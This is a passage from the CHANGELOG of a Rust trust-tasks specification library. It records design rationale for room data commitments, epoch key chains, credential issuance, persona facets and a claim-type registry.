  cannot recompute a root from a listing — a leaf commits to a whole record and a
  listing returns a projection — but it can COUNT, and a host that omits a record
  while committing to a tree holding it contradicts itself inside one exchange,
  with no second party and no anchor. The condition is narrow and stated: no
  prefix, no `sinceVersion`, and `complete: true`. `complete` exists because a
  page bound and a withheld record produce the same shorter array, and a consumer
  that could not tell them apart would either cry wolf on every paged listing or
  learn to ignore the one that mattered.

  Both specs say the part that decides whether any of this works: *serve reads,
  refuse writes* is a rule nobody would guess, so an adverse verdict MUST be
  surfaced in words naming what was observed rather than as a status colour. A
  member who dismisses an icon here is a member who later reads a refused write as
  their own agent malfunctioning, and a detection attributed to the wrong party is
  worse than no detection.

  Scaffolded with `npm run new-spec`. Both generators re-run: 421 specifications
  against 421 TypeScript and 416 Rust modules, all agreeing; `cargo test
  --workspace` green.



## [0.19.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.19.1...trust-tasks-rs-v0.19.2) — 2026-09-09


### Specifications

- **rooms/records/list**: A root names no state, so give it a tree head ([#422](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/422))

`dataCommitment` shipped as a bare root, and the section explaining what it is
  worth ended:

      A host that shows two members two different roots for the same room has
      been caught, and cannot claim a transient.

  That is false. A room moves — every put, curate and retraction changes the tree —
  so two roots taken at two moments differ for the most ordinary reason there is. A
  host shown to have served two different ones answers *there was a write between
  your reads*, and with a bare root nothing contradicts it. The comparison this
  member exists for could not be performed by anybody.

  The error came from taking half of the analogy the same paragraph draws.
  Certificate Transparency does not have this problem because **an STH is a root
  and a tree size**; this family shipped the root and dropped the rest.

  So two members travel with it, both from the snapshot the root was taken over:

  - `headVersion` — the room's highest assigned record version. A version advances
    on exactly the mutations that change the tree, so it names the *state* the root
    describes. Two roots at the same `headVersion` that differ is a host caught,
    with no write to attribute the difference to; two at different ones are two
    moments and a reader must draw nothing from them.
  - `recordCount` — how many records the room held, tombstones included. A reader
    cannot recompute the root from a listing (a leaf commits to a whole record and
    a listing returns a projection), but it can **count**: a host that omits a
    record from a complete unfiltered listing while committing to a tree holding it
    contradicts itself inside one response, with no second party and no anchor.

  Both OPTIONAL in exactly the sense the root is — a host maintaining no tree
  asserts none of it. A host serving `dataCommitment` SHOULD serve both, and a
  reader receiving a root without them MUST NOT compare it against another root.
  Such a root is still usable against a witnessed anchor, where the epoch pins the
  state, which is why it is not simply refused.

  A host can understate both together. That is the point rather than a hole: the
  omission stops being silence and becomes a specific claim about how many records
  the room holds and how far it has been written — which any other member's view,
  and any writer's signed put acknowledgement (vti #1334/#1335), contradicts
  directly. Making an omission attributable is the whole of what this machinery
  buys; it never claimed to make one impossible.

  Not a timestamp: a time is host-asserted and unverifiable, and two roots a second
  apart are not evidence of anything while two roots at one version are.

  `checkCommittedRecordMirror` — added last change — caught both new members on the
  first build and named the two ways to resolve it. That is the guard doing the job
  it was written for, on a question nobody would have got from reading two files.



  Amended after checking how a host would actually compute it: `headVersion` is
  the highest version among the records the root **covers**, derived from the same
  set, and NOT read from the room's own `next_version` counter.

  The two agree for any host that has never erased a record. They are not
  interchangeable, because a root and a counter are *two reads*, and two reads are
  not a snapshot. A write landing between them labels a root with a version from a
  different moment — so two honest members end up holding roots over different
  trees under one version, which reads as equivocation and is not. **A false
  accusation discredits the mechanism rather than the host**, which is the worst
  outcome available here, and it is the same reasoning that put the root and its
  trace in one scan.

  Ordering the two reads does not help, in either direction: whichever is taken
  first, a write in the gap admits a pair that is individually correct and jointly
  false. Only deriving both from one read closes it.

  Stated corollary: a host that **erases** a record — as distinct from retracting
  it, which leaves a tombstone in the tree — moves the root without necessarily
  moving this value. `vti_rooms::storage::purge_record` exists and today has no
  caller outside its own tests, so nothing exposes it; a family that exposes one
  owes this definition another look.



## [0.19.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.19.0...trust-tasks-rs-v0.19.1) — 2026-09-09


### Specifications

- **rooms/records/get**: Traces, and the leaf preimage they need ([#419](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/419))

A commitment lets a reader catch a host that equivocates. A trace is what proves
  a *particular* record sits under a particular root. `trace` is that member, on
  the single-record read.

  Adding it exposed a defect in the commitment already shipped. `DataCommitment`
  described its leaf as "`RecordMetadata` plus its stored content" — exact-sounding
  and not reproducible. `RecordMetadata` is the projection a listing returns: it
  renders `updatedAt` as a timestamp, lifts `epoch` to the top level, carries
  `title` and `description` pulled out of an `open` room's body, and has no
  `pinned` at all. A host hashing what it stores and a reader hashing that
  projection reach different roots, and nothing said which one counted. That was
  survivable while the only use was comparing two roots from the same
  implementation; a trace has to be computable by someone else.

  So the preimage is pinned exactly, as `CommittedRecord`, and it is defined to
  *be* this response payload with `dataCommitment`, `trace` and `ext` removed.
  Reassembly is a deletion rather than a reconstruction, and no copy of the
  ciphertext is carried twice — to be paid for on every read, and to disagree with
  itself on the read where it mattered.

  `status`, `updatedAt`, `pinned` and `author` are added to the response because
  they are committed, and a response omitting them was one no reader could hash.
  They are OPTIONAL so this stays non-breaking for a published 0.1;
  `dependentRequired` makes `status`, `updatedAt` and `dataCommitment` mandatory
  wherever `trace` is present, which is the only place their absence can do harm.
  `author` is a new disclosure on this task — `rooms/records/list` already returns
  it on `open` and `attributed`, so the family withheld nothing, but a
  single-record read now names the writer where before it did not.

  Two things stated rather than left to be discovered:

  - A trace binds a record to a root and says nothing about whether that root is
    the room's. A reader that verifies one against a root the same host handed it
    a moment earlier has checked the host's arithmetic and nothing more.
  - A listing cannot be reconciled against the root at all, not even a complete
    one: a leaf commits to a whole record and a listing returns a projection
    without the body. Reconciliation means reading the records.

  Host-visible break, though not a library one. A host that implemented the old
  wording literally computes a different root than this requires; the generated
  libraries gain only additive surface — `RecordTrace`, and optional members on a
  `#[non_exhaustive]` struct — and reject nothing they used to accept.

  `checkCommittedRecordMirror()` in the registry build guards the one hand-kept
  correspondence this introduces: CommittedRecord's members against the get
  response's, by name. Verified non-vacuous — removing `status` from the response
  fails the build, naming the member and both ways to fix it.



## [0.19.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.11...trust-tasks-rs-v0.19.0) — 2026-09-09


### Fixed

- **rooms/owner/issue-authority**: `validUntil` is REQUIRED; 0.2 requires it ([#418](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/418))

`0.1` typed `validUntil` as optional, so a caller could ask this task for a
  grant that never lapses. DTG Core Credentials requires the property on every
  authority credential, and states the reason: "Unlike the base structure,
  `validUntil` is REQUIRED for a VAC … nothing about the subject's current
  standing is consulted when a VAC is verified, so authority that does not expire
  is authority nobody can withdraw by waiting."

  So `0.1` described a request no conforming implementation could honour. An
  issuer refuses to build the credential; a verifier refuses a chain link that
  carries no expiry. A grant minted without one would have failed at its first use
  at a host, for a reason the holder could not act on.

  This bites hardest here because the task mints a chain ROOT. A root is the grant
  nothing else can withdraw — there is no status list consulted at verification
  and no membership check behind it — so for a root, expiry is not one of several
  ways a grant ends. It is the only one that works without the room reissuing or
  revoking.

  ## No default, deliberately

  A consumer MUST NOT substitute one for an absent value. How long a room's
  authority should last is the owner's judgement about their own room, and a
  recipient that picked a lifetime would be making that judgement silently, in the
  one place the owner cannot see it. Refusing puts the choice back where it
  belongs. A caller with no view should say so with a short value rather than by
  omission — and a shorter value is always safe, since attenuation may only
  narrow, so the root's lifetime is the ceiling on everything derived from it.

  ## Also here

  `0.1` is retired, superseded by `0.2`.

  Found while bumping `verifiable-trust-infrastructure` to dtg-credentials 0.9,
  where `new_vac` stopped accepting an `Option` — the library making the rule
  structural is what surfaced a registry spec that had been out of step since
  Working Draft 02. The generated `0.2` binding types `valid_until` as a plain
  `DateTime`, so the consumer compiles against 0.9 unchanged once it re-pins.

  Sibling specs were checked and are correct as they stand: `issue-membership`
  mints a VMC and `invite` mints a VIC, where the base structure applies and an
  optional `validUntil` is right. This is the only rooms spec that mints a VAC.

  Bindings regenerated; library versions untouched per RELEASING.md.

- **rooms/keys/present**: `audience` and `nonce` could never work; 0.2 removes both ([#415](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/415))


## [0.18.11](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.10...trust-tasks-rs-v0.18.11) — 2026-09-09


### Specifications

- **rooms/records**: A data commitment on the read responses ([#411](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/411))

Second of the verified-reads pieces (#1343's order: the store — merged as
  vti#1346 — then the commitment on read responses, then traces).

  A listing has no completeness property of its own. Records are signed and
  room-bound, so a host cannot forge, alter or relocate one; omitting one from
  a response costs nothing and looks like a room that never held it.
  `dataCommitment` turns that silence into something checkable.

  **The construction is normative**, in the shared schema, because two hosts
  computing different roots over the same room make every comparison
  meaningless. Sorted by key in unsigned byte order; leaf
  `SHA-256(0x00 || JCS(record))`; node `SHA-256(0x01 || left || right)`; an
  odd node promoted and never duplicated — duplicating makes a tree of n
  leaves collide with one of n+1 whose last is repeated; an empty room commits
  to `SHA-256("")` rather than zeroes, since zeroes are what an uninitialised
  buffer looks like.

  The leaf covers the whole record, not its body: a host that could flip
  `status` to retracted, move `pinned`, or rewrite `author` on an attributed
  room rewrites what the room means without touching a byte of ciphertext. The
  plaintext is never involved — a sealed-tier host commits to the ciphertext
  it actually stores.

  Three things the prose says out loud because each has a plausible wrong
  reading. **A commitment read once proves nothing** — it is the host's own
  assertion, and becomes evidence only compared against a root the host did
  not choose for the reader: one given another member, one given earlier, or a
  witnessed anchor. **It is OPTIONAL**, because a host maintaining no tree
  cannot honestly assert a root and its absence is itself informative; a
  consumer MUST NOT read absence as failure or presence as proof. **It commits
  to the whole room, never the page** — a page-scoped root is satisfied by
  construction and could never fail, which would let a member feel checked
  while checking nothing.

  It is evidence at all only because responses are signed (SPEC §7.3 item 7,
  implemented in vti#1334/#1335). An unsigned root is a number from nobody in
  particular, and a host could deny having said it.



## [0.18.10](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.9...trust-tasks-rs-v0.18.10) — 2026-09-09


### Added

- **persona/correlation**: Say whether a link crosses a part of the holder's life ([#408](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/408))

Additive members on `persona/correlation/analyze/1.0`: `crossesFacets` and
  `facetIds` on a finding, `facetId` on each `sharedWith` location.

  **Severity is how linkable. Facets are whether the holder minds.** Two axes,
  kept apart, because collapsing them loses whichever one is inconvenient.

  `severity` is a fact about the value and the proof beneath it — a credential
  presented whole links every verifier that sees it, and that is true whatever
  the holder intended. `crossesFacets` is a fact about the holder's own
  arrangement: a work email in every work profile is linkage they built on
  purpose, and a consumer that alarms on it teaches them to dismiss alarms,
  which costs them the one that matters.

  So the spec is explicit that a maintainer **MUST NOT** reduce severity, or
  omit a finding, because a linkage stays inside one facet. The linkage is
  real either way — two verifiers who see both profiles link the holder
  regardless of which part of their own life they filed each under — and a
  severity that softened on intent would report a false all-clear about
  something a counterparty can still do.

  **Absent is unknown, not false.** A maintainer without facets omits all
  three rather than emitting `crossesFacets: false`, because `false` asserts
  the holder keeps these identities in one part of their life and an
  implementation with no facets has made no such finding.

  **An unarranged profile is not a second facet.** `crossesFacets` is true
  only where two or more DISTINCT facets appear; otherwise every holder who
  has arranged one part of their life and not the rest would see a crossing on
  everything they own.

  **No facet NAME crosses.** The caller holds the facet records and can
  resolve an identifier; the name is the member of a facet worth protecting,
  and this response already carries the linkage map.

  Bindings regenerated per CONTRIBUTING-SPECS.md; no version bump or CHANGELOG
  entry (release-plz owns both). Rust workspace builds --all-features;
  trust-tasks-ts 79/79.



## [0.18.9](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.8...trust-tasks-rs-v0.18.9) — 2026-09-09


### Added

- **persona/facet**: A named part of a life, and what belongs to it ([#405](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/405))

* feat(persona): facet — a named part of a life, and what belongs to it

  A holder who uses this model for a while does not end up with three
  profiles. They end up with twenty — one per site, one per counterparty, one
  made once and no longer explicable — and a flat list of twenty is a list
  nobody reads. A facet is the arrangement over them: Work, Home, Play, and
  whatever else a particular life has in it.

  Three tasks: `put`, `list`, `delete`, all agent-scoped like the pool and the
  profiles they group.

  **Why a Trust Task and not a client preference.** A grouping kept in a
  browser's local storage is a grouping the holder's phone does not have. It
  also tells the maintainer something it cannot otherwise know — that two
  profiles are, to the holder, parts of one life — which turns a linkage
  report from a list of every shared value into a list of the ones crossing a
  boundary the holder actually drew.

  **Membership lives on the facet, not on the attribute.** The obvious
  alternative is a `facetId` member on `persona/attribute/put`, and it is the
  wrong shape for a mechanical reason: that task REPLACES the attribute, and a
  well-behaved consumer does not hold the values it would have to resend —
  `attribute/list` withholds the plaintext of anything resolving to
  `sensitivity: high` unless asked for by name. So such a consumer either
  requests every sensitive value it holds in order to perform an arrangement
  that has nothing to do with values, or sends a put without one and silently
  destroys them. One record on the facet has neither problem.

  **A profile belongs to at most one facet; an attribute may belong to
  several.** The first because a facet is where a consumer reads a profile's
  colour from and two answers is no answer — refused with
  `faceAlreadyPlaced`, whose details name the facet already holding it so a
  producer can offer to move rather than guess. The second because a mobile
  number is genuinely part of both a working life and a home one.

  **`colour` carries a NAME, never a literal.** A hex value cannot be legible
  in a terminal, a light theme and a dark one at once, so a stored one is
  wrong somewhere and the holder cannot know where; and a consumer that
  reserves colours to mean something must be able to keep a decorative choice
  out of that channel, which it can do with a closed set and cannot do with an
  arbitrary value. The eight are distinguishable and none is named for
  success, warning or danger.

  **A facet is an arrangement, not a container.** Delete removes the word and
  the statement about what belonged to it; every profile and attribute
  survives. There is deliberately no `cascade` member — an arrangement that
  could take its members with it is a folder, and a holder who reads it as one
  is right to fear it. `releasedFaces` reports what now belongs nowhere.

  **It never crosses into a trust context.** A facet is the holder's own
  statement that two identities belong to the same part of one life, which is
  exactly the join multiple personas exist to deny a verifier. MUST NOT appear
  in a materialised projection, a disclosure, or any document a verifier
  receives.

  `FacetColour` is added to the persona `_shared` definitions so `put` and
  `list` resolve the same enum; cross-spec `$ref`s outside `_shared` do not
  resolve in this build.



## [0.18.8](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.7...trust-tasks-rs-v0.18.8) — 2026-09-08


### Added

- **rooms**: Let a member's own agent reach a room's host for them ([#402](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/402))

Two tasks, one reason: **the surfaces people actually use cannot reach a
  room's host.** A browser extension or a phone holds a channel to its own
  agent and to no third party, so every host-served room verb is unreachable
  from them — not refused, not degraded, simply unaddressable.

  `rooms/keys/backfill` collapses present → `rooms/epoch/chain` → store into
  one act performed by the party that can perform all three. The member's key
  holder already has the credentials, already mints the presentation, and
  already holds the group state the rungs extend; the only hop it was missing
  was the one the member could not make either. It presents `read` and no
  more — reading a room and reading the parts written earlier are the same
  act — bound to the named host as audience, which is what makes a
  caller-supplied host safe: the presentation is useless anywhere else, and
  the caller is already a member.

  The response carries three numbers because there are three ways it ends,
  and they are not restatements of each other. Nothing served means the
  history begins there or was severed before this member joined. Rungs served
  with the reach unmoved means they sit below a gap — early rather than
  wrong, and a consumer MUST NOT discard them. A consumer reporting only what
  arrived would say "12 rungs stored" over a room that still cannot open a
  word of its history.

  `rooms/owner/register` is `rooms/create` performed by the agent, and it
  closes a half-finished state that is worse than a failure: minting the
  room's identity is the agent's own work and succeeds, so a surface that
  cannot then register it leaves an owner holding a DID and a signing key for
  a room that exists nowhere — real, unrecoverable, and now theirs to keep
  safe by hand. The order is unchanged and still forced: identity first, then
  a host is told about a room that already exists, because a host that named
  the room would be a host the room could not leave.

  Both echo what the recipient actually reached rather than what the caller
  asked for, and both store nothing: a key holder holds custody, not a
  hosting register, and a remembered host is a value that goes stale the
  moment a portable room moves.



## [0.18.7](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.6...trust-tasks-rs-v0.18.7) — 2026-09-08


### Added

- **rooms/owner**: Mint the credentials that make a room joinable ([#401](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/401))

The piece the design note calls "Library only": nothing served "issue this
  member a VMC and a VAC", so an owner minted them by hand with dtg-credentials
  and no surface could create a room and add people to it.

  Three tasks, each signing AS the room with a key the owner's key holder holds:

    invite            a VIC — joining is consent, and this is the artefact
    issue-membership  the VMC a member presents on every operation
    issue-authority   a VAC chain root: read / write / curate / admin

  ## Two design calls worth recording

  **The key is named, not looked up.** Nothing maps a DID to the key it was minted
  with, and inventing that mapping would add a lifecycle to get wrong — one that
  can go stale, be rebuilt incorrectly, or disagree with the DID document after a
  rotation. A wrong key produces a credential that fails to verify against the
  room's DID document, which is loud and at first use. It also matches the grain:
  did:webvh creation already takes an explicit signing_key_id.

  **Three tasks, not four.** A DTG membership credential is half of a pair, and the
  member issues the other half. Room authorization verifies only the grant half —
  `vti_rooms_dtg` compares the presented membership's subject against the chain
  root and never looks for an acknowledgement — so a room is joinable without one.
  Stated in issue-membership rather than left for someone to discover.

  ## Authorization is the key gate and nothing else

  These tasks do not check that the caller is the room's owner. "Owner" is a fact
  about the room's DID controller, and a key holder is not a DID resolver.
  Controlling the signing key and controlling the DID are the same thing while the
  key is the one the document names — and when they have come apart, the credential
  minted here simply fails to verify. The VTA already gates key naming by context,
  with a resource-bound policy limit that binds super-admins too.

  ## The recipient keeps nothing

  No roster, no issuance log. A room's membership and authority live in the
  credentials themselves, so the owner is the only party who knows what they
  issued — which is invariant I1 working, not a gap.

  Seventeen negative-space fixtures. The sharpest is issue-membership refusing a
  `role` in place of a subject: a room that admitted a role would be a room whose
  membership its host could compute.

- **rooms/keys**: Seal and list, so a client can write a sealed room and find one ([#399](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/399))

Two gaps that between them make a room UI impossible, both in the family that
  exists so keys never leave the key holder.

  ## seal — the mirror of open

  A client can read a sealed room and cannot write to one. Sealing needs the
  epoch's storage key, the key never leaves the key holder by design, and nothing
  asked the key holder to seal on a caller's behalf — so every writing surface for
  an `attributed` or `private` room had to *be* the key holder. `pnm rooms put`
  says so in its own help: "open rooms only".

  Plaintext in, ciphertext out, key stays put. It does not write: the caller takes
  the result to a host and presents its own authority there. Sealing and being
  allowed to store are different questions asked of different parties — the key
  holder knows the key and nothing about the room's ACL; the host knows the
  credentials and cannot read a byte.

  `version` is an input because the associated data commits to it. The host
  assigns versions, so a writer does not know it at sealing time; this takes the
  version the writer INTENDS, and a caller that lets the host assign a different
  one finds the record does not open. That is the correct failure — accepting
  whatever came back would mean the binding commits to nothing.

  ## list — where a roomId comes from

  Every other room task takes a `roomId` the caller already knows, and nothing
  said where. A surface could act in a room it was told about out of band and
  could not show a principal their own rooms.

  It reports two epochs per room, and neither alone is enough: `epoch` behind the
  room's own means a commit was not delivered; `earliestReadableEpoch` equal to it
  means the chain has not arrived. Different repairs, and without both a member
  reads "less than I expected" as loss rather than as delivery.

  **Key custody, not membership.** A principal may hold a good VMC for a room whose
  Welcome never came — absent here, correctly. And a key holder not yet told of a
  removal still opens what it already had, which is what removal has always meant.
  A consumer MUST NOT present this as authority to act.

  Nine negative-space fixtures. The sharpest is `list` refusing a `roomId` filter:
  that would turn it into "is my principal in THAT room", a different question
  with no authorization story of its own.



## [0.18.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.5...trust-tasks-rs-v0.18.6) — 2026-09-08


### Added

- **rooms/create**: Let a room choose whether it keeps its past readable ([#397](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/397))

`RetentionPolicy` has been enforceable since OpenVTC/verifiable-trust-infrastructure#1318
  and unchoosable the whole time: hosts refuse an epoch link for a room that does
  not chain, and no room could say it did not. This is the member that makes the
  choice reachable.

  Two values, because that is the whole of the question. `chained`: each advance
  seals the outgoing epoch's key under the incoming one, so every member reads the
  room's whole retained history however long they have been in it — a library.
  `fromJoin`: no rungs, so a member reads only from the epoch their group state is
  at — a stream, or a room under a strict forward-secrecy obligation.

  **Absent means `chained`**, stated in prose and deliberately NOT as a JSON Schema
  `default`: a declared default is materialised by the generated bindings, so an
  absent member would reappear as an explicit one on re-serialisation and break
  round-trip idempotence for every room document written before this existed.

  Immutable for the life of the room, like `visibility` and for the same reason —
  the rungs either exist for an epoch or they do not, and no later change of mind
  can seal key material that was never sealed or unseal what was already severed.

  The cost of `chained` is stated where the choice is made rather than left to be
  discovered: a member's current key reaches every retained epoch, so compromising
  one reaches the room's whole retained history rather than only what came after.

  Six negative-space fixtures. `rooms/create` had none, and it carries two closed
  enums — including `from_join`, which is the plausible wrong spelling of a
  camelCase value.

- **rooms/keys/chain**: Deliver the epoch key chain to a member's own key holder ([#394](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/394))

The last leg of a joining member's backfill, and the half that decides whether
  their *agent* can read the room.

  `rooms/epoch/chain` ([#387](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/387)) gets the rungs from the room's host to the member.
  This gets them from the member to the party that will actually use them. The two
  cannot be collapsed: a host is not permitted to speak to a member's key holder,
  and a key holder does not present the member's credentials to a host.

  Without it, a member who joins reads the room's history in their own client and
  their agent does not — an agent recalling from a room it is plainly a member of,
  finding nothing older than the day it arrived.

  ## Why rooms/keys/ this time

  Every `rooms/keys/*` task terminates at a KeyHolder or an Oracle, and this one
  does too: Member → KeyHolder, their own. That is exactly why the *host*-served
  fetch went to `rooms/epoch/` instead. Same word, two deliveries, two families,
  and the parties block is what tells them apart.

  ## The response answers a question the request cannot

  `earliestReadableEpoch` is not a restatement of what was sent. A rung extends
  reach only if every rung above it is present, so a caller who supplied a set
  with a gap learns so here rather than at the first record that will not open —
  which reads like corruption.

  It is also why a recipient MUST NOT reject rungs it cannot currently use: a rung
  below a gap is early, not wrong, and refusing it would make the natural repair
  (fetch more, send again) fail on the attempt that was about to succeed.

  Worth noting what this recipient can honestly claim and a host could not. A host
  can say how many rungs it holds and nothing about whether they work. The key
  holder is the party that walks them, so this number is computed from keys it
  actually derived.

  ## Authorization

  The entitlement is being the recipient's own principal — not a room credential.
  Fetching the rungs takes a `read` chain the room issued; handing them onward
  takes none, because the recipient is not being asked to believe anything about
  the room. It is being handed material it will verify by trying to use it.

  Six negative-space fixtures, including the empty `links` array: a delivery that
  carries no rungs would otherwise be a success that changed no state.



## [0.18.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.4...trust-tasks-rs-v0.18.5) — 2026-09-08


### Added

- **auth/step-up/approve-response**: Add a recorded status for a bound approval ([#391](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/391))
- **persona/claim-types/list**: Serve the claim-type registry ([#390](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/390))

CLAIM-TYPES.md §6 deferred this until "the first extension type ships". The
  reasoning has not survived contact with the copies: both implementations
  vendored the table, between them they found four holes in it, and each fix
  became a pull request against two repositories that do not own the data. The
  cost being deferred is paid per change, not once.

  The response carries `unregistered` and `strictness` as REQUIRED, not just the
  entries. §4 rule 3 takes the longest registered prefix and the floor and keeps
  whichever is more protective — a client cannot compute that from entries alone,
  and one that hard-codes the floor or the ordering cannot be tightened by a
  maintainer that raises it.

  Exact tokens and family prefixes appear undistinguished, because marking them
  would invite a client to walk only one kind — the hole that let a gated family
  be escaped by inventing a member.

  Authorization is any authenticated caller: the response is a constant, and both
  of the usual answers refuse a caller that legitimately needs it.



## [0.18.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.3...trust-tasks-rs-v0.18.4) — 2026-09-07


### Specifications

- **rooms**: An epoch key chain, so joining a room means being able to read it ([#387](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/387))

A record is sealed under the storage key of the epoch current when it was
  written, and a group key schedule offers no way to derive an earlier epoch's key
  from a later one. That property is what makes removing a member mean something.
  It also means that, left alone, the first membership change makes every record
  already in the room unopenable by everyone — the writer included.

  A room is a library rather than a message stream. What was written is supposed
  to stay readable to whoever is in the room, and a new member joining an
  apparently empty room is the same defect seen from the other side.

  ## The chain

  `rooms/epoch/mint` gains an optional `link`: the outgoing epoch's storage key
  sealed under the incoming one. Minting is the only moment at which one party
  holds both, so it is the only moment the bridge can be made.

  `rooms/epoch/chain` is new — a member fetches the accumulated rungs from the
  host and walks them backwards. Backwards only: a member holding an earlier key
  still derives nothing later, so removal stays exactly as forward-only as
  `rooms/epoch/mint` already describes.

  Rungs are ciphertext under keys no host holds. A host stores them and learns the
  number of epochs a room has had, which the room's epoch number told it already
  — which is why this is a host-served read rather than something the room's owner
  must be online to answer.

  ## Why epoch/ and not keys/

  Every `rooms/keys/*` task terminates at a KeyHolder or an Oracle — a member's
  own agent, in the family that exists so keys never travel. Every host-served
  task is under `create`, `epoch`, `owner` or `records`. This one is
  Member → Host and is epoch bookkeeping, so it belongs beside `epoch/mint`.

  ## What it costs, and where that is chosen

  A chain means a member's current key reaches every retained epoch, so
  compromising one member's current key exposes the room's retained history rather
  than only what came after. That is the cost of a library and it is real. It is
  not chosen by this task: a room that made the other choice produces no rungs, and
  `chain` returns an empty array for it. `link` is optional for that reason as
  well as the mechanical one — it was added to an already-published version, where
  requiring it would break every conforming producer.

  ## Additive, and the struct literals

  `link` on `MintEpochPayload` and the new `EpochLink` shared type are additive
  on the wire, but generated Rust types are plain structs with public fields, so
  existing `MintEpochPayload { .. }` literals need the new member.

  Negative-space fixtures accompany both specs — the rooms family had none, and
  nothing else tests a schema's rejections.



## [0.18.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.2...trust-tasks-rs-v0.18.3) — 2026-09-07


### Specifications

- **provision**: Separate where an admin lives from how far it reaches ([#385](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/385))

`provision/integration` writes the minted admin's ACL entry naming the
  target context, and there is no way to ask for any other shape. That is
  right for every integration-class consumer — a mediator acts where it was
  provisioned — and it makes one consumer unrepresentable: an operator
  console, whose whole job is administering the maintainer, needs an entry
  with no context list at all.

  The obvious spelling, making `context` optional to mean "everywhere", is
  the wrong one. A console still has to keep its own configuration
  somewhere, and that somewhere is one ordinary context; dropping `context`
  would leave it with nowhere to put it, and would collapse "provision me
  everywhere" and "provision me wherever you like" into the same document.

  So `adminScope` is a second axis beside `context`, not a replacement for
  it: `context` says where the admin DID is minted and where its owner
  keeps its configuration, `adminScope` says whether the ACL entry names
  that context or nothing at all. `context` is resolved on every request
  either way.

  Two MUSTs come with it. `unrestricted` is refused with `forbidden` unless
  the relayer is itself a super-admin, because routing a grant through a
  provisioning maintainer does not launder authority the caller does not
  hold. And the outcome is echoed as `summary.adminScope` rather than
  inferred from the ask — a maintainer that predates the member ignores it
  and writes a context-scoped entry, which is otherwise indistinguishable
  from success. `summary.context` is echoed for the same reason: a producer
  that omitted `context` and let inference run currently has no way to learn
  where it landed except by guessing at the maintainer's layout, which is
  precisely the thing the inference rules exist because it cannot do.



## [0.18.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.1...trust-tasks-rs-v0.18.2) — 2026-09-07


### Specifications

- **persona**: A claim-type registry, and the two axes that key on it ([#377](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/377))

* feat(persona): a claim-type registry, and the two axes that key on it

  A holder's attributes carry a type, a value and a provenance, and nothing that
  says how carefully to handle either. Every consumer therefore decides for
  itself whether a card number is shown in the clear — which is to say, nobody
  decides.

  Four mechanisms wanted somewhere stable to attach to: a mask format, a
  sensitivity default, a release requirement, and any mapping to an external
  vocabulary. All four key on the claim type, and the claim type had a *pattern*
  but no *registry* — nothing distinguished `phone.mobile` from `mobile.phone`,
  and both validated.

  ## The registry

  `claim-types.json` names 26 core tokens with, for each, the expected
  `valueType`, a sensitivity, a release requirement, a mask style, whether it is
  in the minimum set, and the OIDC standard claims it answers.
  `CLAIM-TYPES.md` carries the reasoning.

  It does not change the decision `ClaimType` already records — the token stays
  ours, and external vocabularies are mappings applied at presentation. It
  *records* those mappings rather than adopting one, and keeps the two properties
  no flat vocabulary has: a hierarchy (so `payment.*` classifies a family without
  enumerating it) and an open `x:` namespace.

  ## Three axes, kept apart

  - **sensitivity** — how carefully a value is shown *to its own holder*
  - **release** — what it takes to let it *leave*
  - **linkability** — what it *costs* once gone (already computed, by
    `correlation/analyze`)

  A payment card is highly sensitive, release-gated and barely linkable — every
  card number is unique, so knowing one tells a second verifier nothing about the
  first. A passport number is all three. Reading any one as a proxy for another
  builds a consumer that hides the wrong things and warns about the wrong things.

  ## Store the override; derive the default

  `Attribute.sensitivity` and `Attribute.release` are optional, and their absence
  means *the holder did not decide* — not `normal`. A consumer resolves absence
  from the registry, and `attribute/put` MUST NOT persist a resolved default in
  its place: an attribute that recorded one would keep it after the registry
  tightened, so a reclassification would protect new attributes and leave the
  existing ones exposed.

  An unregistered or `x:` token resolves to the conservative answer. That is where
  "absence is most restrictive" belongs — applied to a vocabulary nobody has
  reasoned about, not to an unset field on a known type, where it would mask every
  legal name and teach holders to reveal reflexively.

  ## The half that is not cosmetic

  `attribute/list` gains `includeSensitive`. A listing that asked for values still
  omits the plaintext of a `high` attribute unless it also asks for those.
  Separate from `includeValues` because the two escalations answer different
  callers: a picker wants every name and no card number.

  Masking a value already received defends a screen. It is no defence at all
  against a log, a crash dump, or the memory of the process holding it — the
  control that matters is the one deciding whether the plaintext is sent.

  ## Release, enforced where it can be

  `disclosure/present` MUST refuse a `stepUp` claim without a fresh approval bound
  to **that `previewId`** — `stepUpRequired`, retryable, and the preview is not
  consumed, since refusing for want of an approval must not cost the holder the
  decision they already made. Binding to the session instead would turn "each
